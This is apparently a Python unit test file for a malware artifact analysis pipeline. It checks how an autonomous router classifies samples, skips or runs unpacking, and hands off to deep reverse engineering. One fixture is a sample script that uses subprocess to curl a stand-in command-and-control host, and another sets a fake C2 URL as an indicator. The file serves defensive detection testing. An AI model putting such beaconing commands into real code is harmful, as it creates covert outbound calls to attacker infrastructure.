"""Unit tests for the autonomous one-shot artifact analysis router."""

from __future__ import annotations

import asyncio
from unittest.mock import AsyncMock, patch

from backend.engine.artifact_analyzer import analyze_artifact_flow
from backend.engine.autonomous_router import run_autonomous_enrichment


def test_autonomous_router_logs_script_path_without_unpack() -> None:
    script = b"import subprocess\nsubprocess.Popen(['curl', 'https://example.invalid/c2'])\n"
    rec = asyncio.run(analyze_artifact_flow(script, "drop.py", store=None))
    enriched = asyncio.run(run_autonomous_enrichment(rec, script, store=None))
    log = (enriched.header_meta or {}).get("auto_pipeline_log") or []
    assert (enriched.header_meta or {}).get("auto_pipeline_completed") is True
    assert any("classified=python" in x for x in log)
    assert any("auto_unpack=skipped_script" in x for x in log)
    assert any("result=" in x for x in log)


def test_autonomous_router_runs_deep_re_for_suspect_native_binary() -> None:
    script = b"import socket\n"
    rec = asyncio.run(analyze_artifact_flow(script, "sample.bin", store=None))
    rec.ecosystem = "pe"
    rec.packed_suspect = True
    rec.risk_score = 80
    rec.known_good_lib = None
    fake_raw = b"MZ" + b"\x90" * 512

    with patch("backend.engine.autonomous_router.reunpack_artifact_case", new=AsyncMock(return_value=rec)) as mock_unpack, \
         patch("backend.engine.autonomous_router.run_deep_re_on_case", new=AsyncMock(return_value=rec)) as mock_re:
        enriched = asyncio.run(run_autonomous_enrichment(rec, fake_raw, store=None))

    assert mock_unpack.await_count == 1
    assert mock_re.await_count == 1
    log = (enriched.header_meta or {}).get("auto_pipeline_log") or []
    assert any("auto_unpack=ran(" in x for x in log)
    assert any("auto_deep_re=ran(" in x for x in log)


def test_autonomous_router_skips_heavy_unpack_when_apk_already_has_iocs() -> None:
    script = b"test"
    rec = asyncio.run(analyze_artifact_flow(script, "app.apk", store=None))
    rec.ecosystem = "android-apk"
    rec.embedded_urls = ["https://c2.example.invalid/api"]

    with patch("backend.engine.autonomous_router.reunpack_artifact_case", new=AsyncMock(return_value=rec)) as mock_unpack:
        enriched = asyncio.run(run_autonomous_enrichment(rec, script, store=None))

    assert mock_unpack.await_count == 0
    log = (enriched.header_meta or {}).get("auto_pipeline_log") or []
    assert any("auto_unpack=handled_by_apk_analyzer" in x for x in log)
    assert any("auto_deep_re=handled_by_jadx_dexdump" in x for x in log)
